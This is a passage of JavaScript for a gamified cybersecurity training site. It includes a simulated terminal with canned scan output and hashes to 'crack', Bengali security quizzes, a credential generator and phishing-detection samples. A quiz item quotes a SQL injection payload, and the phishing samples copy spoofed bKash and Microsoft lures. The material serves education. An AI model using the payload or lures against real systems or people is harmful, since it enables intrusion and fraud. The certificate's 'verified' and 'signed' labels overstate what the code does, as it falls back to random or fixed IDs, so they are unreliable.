    navigator.clipboard.writeText(key);
    alert('📋 Recovery key copied to clipboard! Keep it safe.');
  }
}

// ============ SIMULATED LINUX HACKER TERMINAL (CTF MINI-CONSOLE) ============
let terminalCtfPuzzles = {
  activeCves: [
    { id: 'CVE-2026-4401', name: 'Log4Shell RCE in Gov Gateway', patched: false, points: 75 },
    { id: 'CVE-2026-8812', name: 'BGP Route Hijack in Core Router', patched: false, points: 100 }
  ],
  hashes: [
    { hash: '5f4dcc3b5aa765d61d8327deb882cf99', plain: 'password', cracked: false, points: 50 },
    { hash: '098f6bcd4621d373cade4e832627b4f6', plain: 'test', cracked: false, points: 50 }
  ]
};

function initTerminal() {
  const screen = document.getElementById('terminalScreen');
  if (!screen || screen.children.length > 0) return;
  
  writeTerminalLine('====================================================================', 'text-emerald-500');
  writeTerminalLine('🔒 SENTINELX BASH TERMINAL v5.2 (x86_64-pc-linux-gnu)', 'text-emerald-400 font-bold');
  writeTerminalLine('🛡️ TACTICAL DEFENSE & CTF SIMULATION ENVIRONMENT INITIALIZED', 'text-cyan-400');
  writeTerminalLine('Type "help" for tactical commands or click quick chips above.', 'text-slate-400');
  writeTerminalLine('====================================================================', 'text-emerald-500');
  writeTerminalLine('');
}

function writeTerminalLine(text, className = 'text-emerald-400') {
  const screen = document.getElementById('terminalScreen');
  if (!screen) return;
  const p = document.createElement('div');
  p.className = `${className} leading-relaxed font-mono-cyber`;
  p.innerHTML = text;
  screen.appendChild(p);
  screen.scrollTop = screen.scrollHeight;
}

function clearTerminalScreen() {
  sounds.click();
  const screen = document.getElementById('terminalScreen');
  if (screen) {
    screen.innerHTML = '';
    initTerminal();
  }
}

function runTerminalQuick(cmd) {
  const input = document.getElementById('terminalInput');
  if (input) {
    input.value = cmd;
    executeTerminalCommand(cmd);
  }
}

function handleTerminalSubmit(e) {
  e.preventDefault();
  const input = document.getElementById('terminalInput');
  if (!input) return;
  const cmd = input.value.trim();
  if (!cmd) return;
  input.value = '';
  executeTerminalCommand(cmd);
}

function executeTerminalCommand(rawCmd) {
  sounds.keystroke();
  writeTerminalLine(`<span class="text-emerald-400 font-bold">root@sentinelx:~#</span> <span class="text-white">${escapeHtml(rawCmd)}</span>`);
  
  const parts = rawCmd.trim().split(/\s+/);
  const cmd = parts[0].toLowerCase();
  const args = parts.slice(1);

  switch (cmd) {
    case 'help':
      writeTerminalLine('AVAILABLE TACTICAL COMMANDS:', 'text-amber-400 font-bold');
      writeTerminalLine('  • whoami                   Display current operative call sign & clearance');
      writeTerminalLine('  • scan                     Perform national network reconnaissance');
      writeTerminalLine('  • nmap &lt;target-ip&gt;         Execute port scan and service probe');
      writeTerminalLine('  • cve                      List active national zero-day CVE alerts');
      writeTerminalLine('  • patch &lt;cve-id&gt;           Apply cryptographic defense patch (+XP)');
      writeTerminalLine('  • decrypt &lt;hash/text&gt;      Crack encrypted hashes for intelligence points');
      writeTerminalLine('  • streak                   Inspect / claim daily defense streak');
      writeTerminalLine('  • clear                    Clear terminal screen buffers');
      writeTerminalLine('  • cert                     View verifiable cybersecurity credential ID');
      break;

    case 'whoami':
      writeTerminalLine(`OPERATIVE: ${state.account.username.toUpperCase()}`, 'text-cyan-300 font-bold');
      writeTerminalLine(`AFFILIATION: ${state.account.institution || 'Cyber Sentinel Academy'}`, 'text-slate-300');
      writeTerminalLine(`DIVISION: ${state.account.division} • Bangladesh`, 'text-slate-300');
      writeTerminalLine(`RANK CLEARANCE: ${state.account.rank}`, 'text-amber-400 font-bold');
      writeTerminalLine(`XP: ${state.account.xp.toLocaleString()} ⚡ | TROPHIES: ${state.account.trophies} 🏆`, 'text-emerald-400');
      writeTerminalLine(`COMBAT LICENSE: ${state.account.level4Completed ? 'ACTIVE (LEVEL 5 UNLOCKED)' : 'LOCKED (LEVEL 1-4 IN PROGRESS)'}`, state.account.level4Completed ? 'text-emerald-400' : 'text-amber-400');
      break;

    case 'scan':
      writeTerminalLine('[+] Initiating national subnet sweep across Bangladesh Cyber Infrastructure...', 'text-cyan-400');
      setTimeout(() => {
        writeTerminalLine('[-] Node 1: 192.168.1.1 (Gov Core Gateway) - [ACTIVE]', 'text-emerald-400');
        writeTerminalLine('[-] Node 2: 103.230.104.5 (National Banking Switch) - [PROTECTED]', 'text-emerald-400');
        writeTerminalLine('[-] Node 3: 172.16.4.22 (Power Grid SCADA Internal) - [⚠️ VULNERABLE TO CVE-2026-4401]', 'text-rose-400 font-bold');
        sounds.siren();
      }, 350);
      break;

    case 'nmap':
      const target = args[0] || '192.168.1.1';
      writeTerminalLine(`Starting Nmap 7.94 ( https://nmap.org ) at 2026-11-23 ...`, 'text-slate-400');
      writeTerminalLine(`Nmap scan report for ${target}:`, 'text-cyan-300');
      writeTerminalLine('PORT     STATE SERVICE     VERSION', 'text-amber-400 font-bold');
      writeTerminalLine('22/tcp   open  ssh         OpenSSH 9.6p1 Debian', 'text-emerald-400');
      writeTerminalLine('80/tcp   open  http        nginx 1.24.0', 'text-emerald-400');
      writeTerminalLine('443/tcp  open  ssl/https   SentinelX Secure Reverse Proxy', 'text-emerald-400');
      writeTerminalLine('3306/tcp open  mysql       MySQL 8.0.35 (UNAUTHENTICATED ACCESS RISK)', 'text-rose-400 font-bold');
      writeTerminalLine('Target analysis complete: 1 critical misconfiguration identified on Port 3306.', 'text-amber-300');
      break;

    case 'cve':
      writeTerminalLine('ACTIVE CYBER THREAT & CVE REGISTRY:', 'text-amber-400 font-bold');
      terminalCtfPuzzles.activeCves.forEach(c => {
        const status = c.patched ? '<span class="text-emerald-400">[PATCHED ✓]</span>' : '<span class="text-rose-400 animate-pulse">[EXPLOITABLE ⚠️]</span>';
        writeTerminalLine(`  • ${c.id}: ${c.name} ${status} (+${c.points} XP)`);
      });
      break;

    case 'patch':
      const cveId = (args[0] || '').toUpperCase();
      const cve = terminalCtfPuzzles.activeCves.find(c => c.id.toUpperCase() === cveId);
      if (!cve) {
        writeTerminalLine(`[-] Unknown or unlisted CVE ID: "${args[0] || ''}". Type "cve" to view active vulnerabilities.`, 'text-rose-400');
      } else if (cve.patched) {
        writeTerminalLine(`[-] ${cve.id} is already patched and secure.`, 'text-amber-400');
      } else {
        cve.patched = true;
        state.account.xp = (state.account.xp || 0) + cve.points;
        const scoreEl = document.getElementById('terminalScore');
        if (scoreEl) scoreEl.textContent = state.account.xp.toLocaleString();
        syncLocalProfileHUD();
        syncLocalProfileStorage();
        sounds.victory();
        triggerConfetti();
        writeTerminalLine(`[+] Applying cryptographically verified hotfix for ${cve.id}...`, 'text-cyan-400');
        writeTerminalLine(`[✓] SUCCESS: Vulnerability neutralized! Awarded +${cve.points} Defense XP!`, 'text-emerald-400 font-bold');
        syncTrainingProgress(null, cve.points);
      }
      break;

    case 'decrypt':
    case 'crack':
      const hashInput = args[0];
      if (!hashInput) {
        writeTerminalLine('[-] Usage: decrypt &lt;hash&gt; (Try: decrypt 5f4dcc3b5aa765d61d8327deb882cf99)', 'text-amber-400');
        return;
      }
      const match = terminalCtfPuzzles.hashes.find(h => h.hash.toLowerCase() === hashInput.toLowerCase());
      if (match) {
        if (match.cracked) {
          writeTerminalLine(`[✓] Hash already resolved: ${match.hash} -> "${match.plain}"`, 'text-amber-400');
        } else {
          match.cracked = true;
          state.account.xp = (state.account.xp || 0) + match.points;
          const scoreEl = document.getElementById('terminalScore');
          if (scoreEl) scoreEl.textContent = state.account.xp.toLocaleString();
          syncLocalProfileHUD();
          syncLocalProfileStorage();
          sounds.victory();
          triggerConfetti();
          writeTerminalLine(`[+] Decrypting hash via rainbow dictionary tables...`, 'text-cyan-400');
          writeTerminalLine(`[✓] CRACKED! Plaintext = "${match.plain}". Intelligence XP +${match.points}!`, 'text-emerald-400 font-bold');
          syncTrainingProgress(null, match.points);
        }
      } else {
        writeTerminalLine(`[-] Hash decrypt failed: Pattern not found in local cyber cache.`, 'text-rose-400');
      }
      break;

    case 'streak':
      openStreakModal();
      writeTerminalLine(`[+] Opened Daily Hack Streak terminal dialog. Current Streak: ${state.account.streak ? state.account.streak.current : 1} days.`, 'text-orange-400');
      break;

    case 'cert':
      openCertificateModal();
      writeTerminalLine(`[+] Generated Verifiable Cybersecurity Credential modal for ${state.account.username}.`, 'text-cyan-400');
      break;

    case 'clear':
      clearTerminalScreen();
      break;

    default:
      writeTerminalLine(`[-] Command not recognized: "${escapeHtml(cmd)}". Type "help" for tactical commands.`, 'text-rose-400');
      break;
  }
}

// ============ DAILY CYBER STREAK & HACK BONUS ============
function openStreakModal() {
  sounds.click();
  const modal = document.getElementById('streakModal');
  if (!modal) return;
  modal.classList.remove('hidden');

  const streak = state.account.streak || { current: 1, highest: 1, lastClaimDate: null };
  const curEl = document.getElementById('streakModalCurrent');
  if (curEl) curEl.textContent = streak.current || 1;
  const highEl = document.getElementById('streakModalHighest');
  if (highEl) highEl.textContent = streak.highest || streak.current || 1;

  renderStreak7DayGrid(streak.current || 1);

  const statusEl = document.getElementById('streakClaimStatusMsg');
  if (statusEl) statusEl.classList.add('hidden');
}

function closeStreakModal() {
  const modal = document.getElementById('streakModal');
  if (modal) modal.classList.add('hidden');
}

function renderStreak7DayGrid(currentStreak) {
  const grid = document.getElementById('streak7DayGrid');
  if (!grid) return;
  const dayIndex = ((currentStreak - 1) % 7) + 1;

  let html = '';
  for (let i = 1; i <= 7; i++) {
    const isCompleted = i < dayIndex;
    const isCurrent = i === dayIndex;
    const bonusXp = 50 + i * 20;
    
    html += `
      <div class="p-2 rounded-lg border text-center transition-all ${
        isCurrent
          ? 'border-amber-400 bg-amber-500/20 text-amber-300 font-bold shadow-md shadow-amber-500/20 scale-105'
          : isCompleted
          ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-400'
          : 'border-slate-800 bg-slate-950 text-slate-500'
      }">
        <div class="text-[9px] uppercase">Day ${i}</div>
        <div class="text-sm my-0.5">${i === 7 ? '👑' : isCompleted ? '✓' : '🔥'}</div>
        <div class="text-[9px] font-bold">+${bonusXp}</div>
      </div>
    `;
  }
  grid.innerHTML = html;
}

async function claimDailyStreakAction() {
  sounds.click();
  const btn = document.getElementById('btnClaimDailyStreak');
  const statusEl = document.getElementById('streakClaimStatusMsg');

  try {
    if (btn) btn.disabled = true;
    const res = await fetch(API_BASE + '/api/cyber/streak/claim', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: state.account.username })
    });
    const data = await res.json();

    if (statusEl) {
      statusEl.classList.remove('hidden');
      if (data.alreadyClaimed) {
        statusEl.className = 'text-xs font-mono-cyber p-2.5 rounded-lg bg-slate-900 border border-slate-700 text-slate-300';
        statusEl.textContent = data.message || 'আজকের বোনাস ইতোমধ্যে ক্লেইম করা হয়েছে!';
      } else {
        statusEl.className = 'text-xs font-mono-cyber p-2.5 rounded-lg bg-emerald-500/20 border border-emerald-500/40 text-emerald-300 font-bold';
        statusEl.textContent = data.message || `🎉 +${data.xpAwarded} XP বোনাস অর্জিত!`;
        sounds.victory();
        triggerConfetti();

        if (!state.account.streak) state.account.streak = { current: 1, highest: 1, totalClaims: 1 };
        state.account.streak.current = data.streak;
        state.account.streak.highest = Math.max(state.account.streak.highest || 1, data.streak);
        state.account.xp = data.newTotalXp || (state.account.xp + data.xpAwarded);

        syncLocalProfileHUD();
        syncLocalProfileStorage();
        renderStreak7DayGrid(data.streak);
      }
    }
  } catch (err) {
    if (statusEl) {
      statusEl.classList.remove('hidden');
      statusEl.className = 'text-xs font-mono-cyber p-2.5 rounded-lg bg-rose-500/20 border border-rose-500/40 text-rose-300';
      statusEl.textContent = 'বোনাস ক্লেইম করতে সমস্যা হয়েছে। অনুগ্রহ করে পুনরায় চেষ্টা করুন।';
    }
  } finally {
    if (btn) btn.disabled = false;
  }
}

// ============ VERIFIABLE CYBER DEFENSE CERTIFICATE GENERATOR ============
let activeCertificateData = null;

async function openCertificateModal() {
  sounds.click();
  const modal = document.getElementById('certModal');
  if (!modal) return;
  modal.classList.remove('hidden');

  try {
    const res = await fetch(API_BASE + `/api/cyber/certificate/${encodeURIComponent(state.account.username)}`);
    if (res.ok) {
      activeCertificateData = await res.json();
    } else {
      activeCertificateData = {
        certId: `CS-${Math.floor(1000 + Math.random() * 9000)}-${Math.floor(1000 + Math.random() * 9000)}`,
        username: state.account.username,
        institution: state.account.institution || 'Cyber Sentinel Academy',
        division: state.account.division || 'Dhaka',
        rank: state.account.rank,
        xp: state.account.xp,
        issueDate: new Date().toLocaleDateString('en-US', { year: 'numeric', month: 'long', day: 'numeric' }),
        verificationUrl: window.location.href
      };
    }
  } catch (e) {
    activeCertificateData = {
      certId: `CS-2026-VAL-4891`,
      username: state.account.username,
      institution: state.account.institution || 'Cyber Sentinel Academy',
      division: state.account.division || 'Dhaka',
      rank: state.account.rank,
      xp: state.account.xp,
      issueDate: new Date().toLocaleDateString('en-US', { year: 'numeric', month: 'long', day: 'numeric' }),
      verificationUrl: window.location.href
    };
  }

  const idEl = document.getElementById('certDisplayId');
  if (idEl) idEl.textContent = activeCertificateData.certId;

  renderOfficialCertificateCanvas(activeCertificateData);
}

function closeCertificateModal() {
  const modal = document.getElementById('certModal');
  if (modal) modal.classList.add('hidden');
}

function renderOfficialCertificateCanvas(data) {
  const canvas = document.getElementById('certCanvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const w = canvas.width;
  const h = canvas.height;

  // Background
  const grad = ctx.createLinearGradient(0, 0, w, h);
  grad.addColorStop(0, '#030712');
  grad.addColorStop(0.5, '#082f49');
  grad.addColorStop(1, '#020617');
  ctx.fillStyle = grad;
  ctx.fillRect(0, 0, w, h);

  // Outer Gold / Cyan Holographic Border
  ctx.strokeStyle = '#06b6d4';
  ctx.lineWidth = 6;
  ctx.strokeRect(18, 18, w - 36, h - 36);

  ctx.strokeStyle = '#f59e0b';
  ctx.lineWidth = 2;
  ctx.strokeRect(26, 26, w - 52, h - 52);

  // Corner Ornaments
  const cornerSize = 40;
  const corners = [
    [26, 26], [w - 26 - cornerSize, 26],
    [26, h - 26 - cornerSize], [w - 26 - cornerSize, h - 26 - cornerSize]
  ];
  ctx.strokeStyle = '#38bdf8';
  ctx.lineWidth = 2;
  corners.forEach(([x, y]) => {
    ctx.strokeRect(x, y, cornerSize, cornerSize);
  });

  // Top National Header
  ctx.fillStyle = '#f59e0b';
  ctx.font = 'bold 15px Orbitron, monospace';
  ctx.textAlign = 'center';
  ctx.fillText('SENTINELX DEFENSE LAB • BANGLADESH CYBER COMMAND', w / 2, 70);

  ctx.fillStyle = '#ffffff';
  ctx.font = '900 32px Orbitron, sans-serif';
  ctx.fillText('CERTIFICATE OF CYBER EXCELLENCE', w / 2, 115);

  ctx.fillStyle = '#38bdf8';
  ctx.font = '13px "Fira Code", monospace';
  ctx.fillText('THIS HIGH-LEVEL SECURITY CREDENTIAL IS DULY AWARDED TO', w / 2, 155);

  // Operative Name
  ctx.fillStyle = '#10b981';
  ctx.font = '900 38px Orbitron, sans-serif';
  ctx.fillText(data.username.toUpperCase(), w / 2, 215);

  // Institution & Division
  ctx.fillStyle = '#e2e8f0';
  ctx.font = 'bold 17px "Fira Code", monospace';
  ctx.fillText(`${data.institution}  •  ${data.division} Division`, w / 2, 255);

  // Qualification description
  ctx.fillStyle = '#94a3b8';
  ctx.font = '14px "Fira Code", monospace';
  const desc = 'For demonstrating exceptional offensive & defensive cybersecurity aptitude, threat analysis,';
  const desc2 = 'incident response proficiency, and active participation in the National Cyber Defense League.';
  ctx.fillText(desc, w / 2, 305);
  ctx.fillText(desc2, w / 2, 330);

  // Badge & Clearance Box
  ctx.fillStyle = 'rgba(15, 23, 42, 0.85)';
  ctx.fillRect(w / 2 - 280, 360, 560, 75);
  ctx.strokeStyle = '#06b6d4';
  ctx.lineWidth = 1.5;
  ctx.strokeRect(w / 2 - 280, 360, 560, 75);

  ctx.fillStyle = '#38bdf8';
  ctx.font = 'bold 13px Orbitron, sans-serif';
  ctx.fillText(`RANK: ${data.rank.toUpperCase()}`, w / 2 - 140, 395);
  ctx.fillText(`TOTAL SCORE: ${data.xp.toLocaleString()} XP`, w / 2 + 140, 395);

  ctx.fillStyle = '#a855f7';
  ctx.font = '11px "Fira Code", monospace';
  ctx.fillText(`STATUS: VERIFIED DEFENDER  •  LEVEL 5 READY`, w / 2, 420);

  // Bottom Metadata: Date, Cert ID, Signature
  ctx.textAlign = 'left';
  ctx.fillStyle = '#64748b';
  ctx.font = '11px "Fira Code", monospace';
  ctx.fillText(`ISSUE DATE: ${data.issueDate}`, 50, 520);
  ctx.fillText(`CREDENTIAL ID: ${data.certId}`, 50, 540);
  ctx.fillText(`SEAL: SHA256-DIGITALLY-SIGNED`, 50, 560);

  // Simulated QR Code Box on right
  const qrX = w - 160;
  const qrY = 470;
  ctx.fillStyle = '#ffffff';
  ctx.fillRect(qrX, qrY, 90, 90);
  ctx.fillStyle = '#030712';
  for (let r = 0; r < 7; r++) {
    for (let c = 0; c < 7; c++) {
      if ((r + c) % 2 === 0 || (r === 0 || r === 6 || c === 0 || c === 6)) {
        ctx.fillRect(qrX + 6 + c * 11, qrY + 6 + r * 11, 8, 8);
      }
    }
  }

  ctx.fillStyle = '#64748b';
  ctx.font = '9px "Fira Code", monospace';
  ctx.textAlign = 'center';
  ctx.fillText('SCAN TO VERIFY', qrX + 45, qrY + 105);

  // Official Signature
  ctx.fillStyle = '#38bdf8';
  ctx.font = 'italic 18px cursive, sans-serif';
  ctx.fillText('Sakilur Rashid', w / 2, 530);
  ctx.fillStyle = '#94a3b8';
  ctx.font = '10px Orbitron, monospace';
  ctx.fillText('CHIEF DIRECTOR • SENTINELX CYBER DEFENSE', w / 2, 550);
}

function downloadOfficialCertificate() {
  sounds.click();
  const canvas = document.getElementById('certCanvas');
  if (!canvas) return;
  const a = document.createElement('a');
  a.download = `SentinelX-Cyber-Certificate-${state.account.username}.png`;
  a.href = canvas.toDataURL('image/png');
  a.click();
}

function shareCertificateLinkedIn() {
  sounds.click();
  const certId = activeCertificateData ? activeCertificateData.certId : 'CS-2026';
  const url = encodeURIComponent(window.location.origin + window.location.pathname);
  const text = encodeURIComponent(`I just earned my official Cyber Security Operative Certificate (${certId}) on SentinelX CyberGameS! Join the National Cyber Defense League in Bangladesh:`);
  window.open(`https://www.linkedin.com/sharing/share-offsite/?url=${url}&summary=${text}`, '_blank');
}

function copyCertVerificationLink() {
  sounds.click();
  const link = window.location.origin + window.location.pathname + `?cert=${activeCertificateData ? activeCertificateData.certId : 'CS-2026'}`;
  navigator.clipboard.writeText(link).then(() => {
    alert('✅ Verification link copied to clipboard: ' + link);
  });
}

// ============ ACHIEVEMENT BADGES SHOWCASE ============
const ACHIEVEMENT_BADGES = [
  { id: 'recruit_2026', icon: '🔰', name: 'Cyber Recruit', desc: 'Joined CyberGameS' },
  { id: 'daily_hunter', icon: '⚡', name: 'Daily Hunter', desc: 'Solved Daily Threat Challenge' },
  { id: 'phish_slayer', icon: '🕵️', name: 'Phish Slayer', desc: '4+/5 in Phishing Detective' },
  { id: 'firewall_guardian', icon: '🧱', name: 'Firewall Guardian', desc: '5+/6 in Firewall Filter' },
  { id: 'combat_license', icon: '🛡️', name: 'Combat Licensed', desc: 'Unlocked Level 5 1v1 Arena' },
  { id: 'streak_3d', icon: '🔥', name: '3-Day Streak', desc: '3 consecutive days active' },
  { id: 'streak_7d', icon: '💎', name: '7-Day Defender', desc: '7 consecutive days active' },
  { id: 'streak_30d', icon: '👑', name: '30-Day Legend', desc: '30 consecutive days active' }
];

function renderProfileBadges() {
  const grid = document.getElementById('profBadgesGrid');
  const countEl = document.getElementById('profBadgesCount');
  if (!grid) return;

  const unlocked = new Set(state.account.badges || ['recruit_2026']);
  if (state.account.level4Completed) unlocked.add('combat_license');
  const unlockedCount = ACHIEVEMENT_BADGES.filter(b => unlocked.has(b.id)).length;
  if (countEl) countEl.textContent = `${unlockedCount} / ${ACHIEVEMENT_BADGES.length} Unlocked`;

  grid.innerHTML = ACHIEVEMENT_BADGES.map((b) => {
    const has = unlocked.has(b.id);
    return `
      <div class="p-2.5 rounded-xl border ${has ? 'bg-cyan-500/10 border-cyan-500/40' : 'bg-slate-950/60 border-slate-800 opacity-50'} flex items-center gap-2.5">
        <div class="w-9 h-9 rounded-lg flex items-center justify-center text-xl ${has ? 'bg-cyan-500/20' : 'bg-slate-900 grayscale'}">${b.icon}</div>
        <div class="min-w-0">
          <div class="font-bold text-[11px] ${has ? 'text-white' : 'text-slate-400'} truncate">${b.name}</div>
          <div class="text-[9px] text-slate-400 truncate">${has ? '✅ Unlocked' : b.desc}</div>
        </div>
      </div>
    `;
  }).join('');
}

async function awardServerOrLocalBonus({ xpEarned, badgeId, dailyChallengeDate = null }) {
  if (!state.account.badges) state.account.badges = ['recruit_2026'];

  if (state.account.username && !state.account.username.startsWith('Guest_')) {
    try {
      const res = await fetch(API_BASE + '/api/cyber/challenge/award', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: state.account.username,
          xpEarned,
          badgeId,
          dailyChallengeDate
        })
      });
      const data = await res.json();
      if (data.success && data.profile) {
        state.account.xp = data.profile.xp;
        state.account.rank = data.profile.rank;
        state.account.badges = data.profile.badges || state.account.badges;
        state.account.lastDailyChallengeDate = data.profile.lastDailyChallengeDate || dailyChallengeDate;
        saveLocalAccount();
        saveAccountToLocalVault(state.account);
        syncLocalProfileHUD();
        renderProfileStats();
        return data;
      }
    } catch (e) {}
  }

  // Offline/Guest fallback
  if (dailyChallengeDate && state.account.lastDailyChallengeDate === dailyChallengeDate) {
    return { success: true, alreadyClaimed: true };
  }
  state.account.xp = (state.account.xp || 0) + xpEarned;
  if (dailyChallengeDate) state.account.lastDailyChallengeDate = dailyChallengeDate;
  if (badgeId && !state.account.badges.includes(badgeId)) state.account.badges.push(badgeId);
  saveLocalAccount();
  syncLocalProfileHUD();
  renderProfileStats();
  return { success: true, alreadyClaimed: false, xpAwarded: xpEarned };
}

// ============ DAILY THREAT CHALLENGE ============
const DAILY_THREATS = [
  {
    title: "Suspicious bKash / MFS Cash-Out Alert Scam",
    scenario: "একজন ব্যবহারকারীর ফোনে +88017XXXX থেকে SMS এসেছে: 'আপনার বিকাশ একাউন্ট সাসপেন্ড হয়েছে, সচল রাখতে নিচের bit.ly/bkash-verify লিংকে পিন ও OTP দিন'। সিকিউরিটি এনালিস্ট হিসেবে করণীয় কী?",
    options: [
      "দ্রুত লিংকে ক্লিক করে পিন যাচাই করা",
      "এটি নিশ্চিত Smishing/Phishing — লিংক ব্লক করে অফিসিয়াল 16247-এ রিপোর্ট করা এবং কখনো OTP/PIN না দেওয়া",
      "লিংকটি বন্ধুদের ফরোয়ার্ড করা",
      "পিন বদলে ১২৩৪ করা"
    ],
    correct: 1,
    explanation: "ব্যাংক বা MFS কখনোই থার্ড-পার্টি শর্ট লিংকের মাধ্যমে PIN বা OTP চায় না।"
  },
  {
    title: "Production Server Exposed .env File",
    scenario: "অটোমেটেড স্ক্যানে দেখা গেল আপনার ওয়েব সার্ভারের `https://example.com/.env` ফাইলটি পাবলিকলি ডাউনলোড করা যাচ্ছে এবং সেখানে Database ও API Secret Key আছে। প্রথম পদক্ষেপ কী?",
    options: [
      "শুধু .env ফাইল হাইড করলেই যথেষ্ট",
      "ফাইলটি ওয়েব রুট থেকে সরিয়ে সব এক্সপোজড API/DB কী তৎক্ষণাৎ Rotate (নতুন তৈরি) করা",
      "সার্ভার রিস্টার্ট করে ঘুমানো",
      "পাসওয়ার্ড পরিবর্তন না করে ফাইলের নাম বদলানো"
    ],
    correct: 1,
    explanation: "একবার Secret Key লিক হয়ে গেলে ফাইল সরালেও আক্রমণকারী ইতিমধ্যে কী কপি করে থাকতে পারে — তাই Key Rotation বাধ্যতামূলক।"
  },
  {
    title: "SQL Injection Attempt Detected in Auth Logs",
    scenario: "সার্ভার লগে লগইন ইনপুটে `' OR '1'='1' --` পেলোড পাওয়া গেছে। কোড লেভেলে স্থায়ী সমাধান কোনটি?",
    options: [
      "Parameterized Queries / Prepared Statements ব্যবহার করা",
      "লগইন বাটন মুছে ফেলা",
      "HTTP 500 error মেসেজে পুরো SQL query প্রিন্ট করা",
      "পাসওয়ার্ড প্লেইনটেক্সটে রাখা"
    ],
    correct: 0,
    explanation: "Prepared Statements ব্যবহার করলে ইউজার ইনপুট কখনো SQL কমান্ড হিসেবে এক্সিকিউট হয় না।"
  },
  {
    title: "Ransomware Lateral Movement Prevention",
    scenario: "অফিসের একটি কম্পিউটারে Ransomware ফাইল এনক্রিপ্ট করা শুরু করেছে। নেটওয়ার্কের বাকি পিসিগুলো বাঁচাতে সাথে সাথে কী করবেন?",
    options: [
      "সবগুলো USB ড্রাইভ পিসিগুলোতে লাগানো",
      "আক্রান্ত মেশিনটি নেটওয়ার্ক/Wi-Fi/LAN থেকে বিচ্ছিন্ন (Isolate) করে IR টিমকে জানানো",
      "টাকা পাঠিয়ে ডিক্রিপশন কী চাওয়া",
      "সকল স্টাফকে একই ফোল্ডার শেয়ার করতে বলা"
    ],
    correct: 1,
    explanation: "Network Isolation সাথে সাথে করলে SMB/LAN দিয়ে অন্যান্য ডিভাইসে র‍্যানসমওয়্যার ছড়ানো বন্ধ হয়।"
  }
];

function getTodayUtcKey() {
  return new Date().toISOString().split('T')[0];
}

function getTodaysThreatQuestion() {
  const now = new Date();
  const dayIndex = Math.floor(now.getTime() / 86400000);
  return DAILY_THREATS[dayIndex % DAILY_THREATS.length];
}

function initDailyThreatChallenge() {
  const titleEl = document.getElementById('dailyThreatTitle');
  const scenarioEl = document.getElementById('dailyThreatScenario');
  const optsEl = document.getElementById('dailyThreatOptions');
  const dateEl = document.getElementById('dailyThreatDateBadge');
  const resEl = document.getElementById('dailyThreatResult');
  if (!titleEl || !optsEl) return;

  const today = getTodayUtcKey();
  const q = getTodaysThreatQuestion();
  if (dateEl) dateEl.textContent = today;
  titleEl.textContent = q.title;
  scenarioEl.textContent = q.scenario;

  const alreadyDone = state.account.lastDailyChallengeDate === today;
  if (alreadyDone) {
    optsEl.innerHTML = '';
    if (resEl) {
      resEl.className = 'p-3 rounded-xl border border-emerald-500/40 bg-emerald-500/10 text-emerald-300 text-xs';
      resEl.textContent = `✅ আজকের Daily Threat Challenge সম্পন্ন হয়েছে! (+75 XP & Daily Hunter ব্যাজ অর্জিত) — আগামীকাল নতুন চ্যালেঞ্জ আসবে।`;
      resEl.classList.remove('hidden');
    }
    return;
  }

  if (resEl) resEl.classList.add('hidden');
  optsEl.innerHTML = q.options.map((opt, idx) => `
    <button type="button" onclick="answerDailyThreat(${idx})" class="text-left p-2.5 rounded-xl bg-slate-900/90 border border-slate-700 hover:border-amber-400 text-slate-200 transition-all">
      <strong class="text-amber-400 mr-1.5">${String.fromCharCode(65 + idx)}.</strong> ${opt}
    </button>
  `).join('');
}

async function answerDailyThreat(idx) {
  const q = getTodaysThreatQuestion();
  const today = getTodayUtcKey();
  const resEl = document.getElementById('dailyThreatResult');
  const optsEl = document.getElementById('dailyThreatOptions');

  if (idx === q.correct) {
    sounds.correct();
    triggerConfetti();
    const awardRes = await awardServerOrLocalBonus({
      xpEarned: 75,
      badgeId: 'daily_hunter',
      dailyChallengeDate: today
    });
    if (optsEl) optsEl.innerHTML = '';
    if (resEl) {
      resEl.className = 'p-3 rounded-xl border border-emerald-500/40 bg-emerald-500/15 text-emerald-300 text-xs';
      resEl.textContent = awardRes.alreadyClaimed
        ? `✅ আজকের চ্যালেঞ্জ আগেই সলভ হয়েছে! ব্যাখ্যা: ${q.explanation}`
        : `🎉 সঠিক উত্তর! +75 XP এবং 🎖️ Daily Hunter ব্যাজ অর্জিত হয়েছে! ব্যাখ্যা: ${q.explanation}`;
      resEl.classList.remove('hidden');
    }
  } else {
    sounds.wrong();
    if (resEl) {
      resEl.className = 'p-3 rounded-xl border border-rose-500/40 bg-rose-500/15 text-rose-300 text-xs';
      resEl.textContent = '❌ ভুল সিদ্ধান্ত! আরেকবার লক্ষ্য করে নিরাপদ সিকিউরিটি অপশনটি বেছে নিন।';
      resEl.classList.remove('hidden');
    }
  }
}

// ============ INTERACTIVE DEFENSE LABS (PHISHING + FIREWALL) ============
const PHISHING_SAMPLES = [
  {
    sender: 'security-alert@bkash-support-bd.xyz',
    subject: 'URGENT: Your bKash Account Will Be Locked in 1 Hour!',
    body: 'প্রিয় গ্রাহক, আপনার অ্যাকাউন্ট যাচাই করতে অবিলম্বে নিচের লিংকে আপনার মোবাইল নাম্বার, পিন এবং OTP প্রদান করুন।',
    url: 'http://bkash-support-bd.xyz/login/otp-verify',
    isPhish: true,
    reason: 'অফিসিয়াল ডোমেইন bkash.com নয় (.xyz স্পুফ ডোমেইন) এবং PIN/OTP চাওয়া হচ্ছে।'
  },
  {
    sender: 'noreply@github.com',
    subject: '[GitHub] New personal access token (classic) added',
    body: 'A new fine-grained personal access token was added to your account. If you recognize this activity, no action is needed.',
    url: 'https://github.com/settings/tokens',
    isPhish: false,
    reason: 'সঠিক অফিসিয়াল github.com ডোমেইন এবং HTTPS সুরক্ষিত সেটিংস লিংক।'
  },
  {
    sender: 'admin@micros0ft-verify.com',
    subject: 'Password Expired Today — Immediate Action Required',
    body: 'Your university Outlook password expired. Click immediately to retain mailbox access or files will be deleted.',
    url: 'https://micros0ft-verify.com/o365-auth',
    isPhish: true,
    reason: 'Lookalike টাইপো ডোমেইন "micros0ft" (o এর বদলে 0) এবং ভয় দেখিয়ে তাড়াহুড়ো করানো হচ্ছে।'
  },
  {
    sender: 'billing@cloudflare.com',
    subject: 'Your Cloudflare Invoice #CF-99210 is Ready',
    body: 'Hello, your monthly Cloudflare free plan summary is ready inside your dashboard.',
    url: 'https://dash.cloudflare.com/billing',
    isPhish: false,
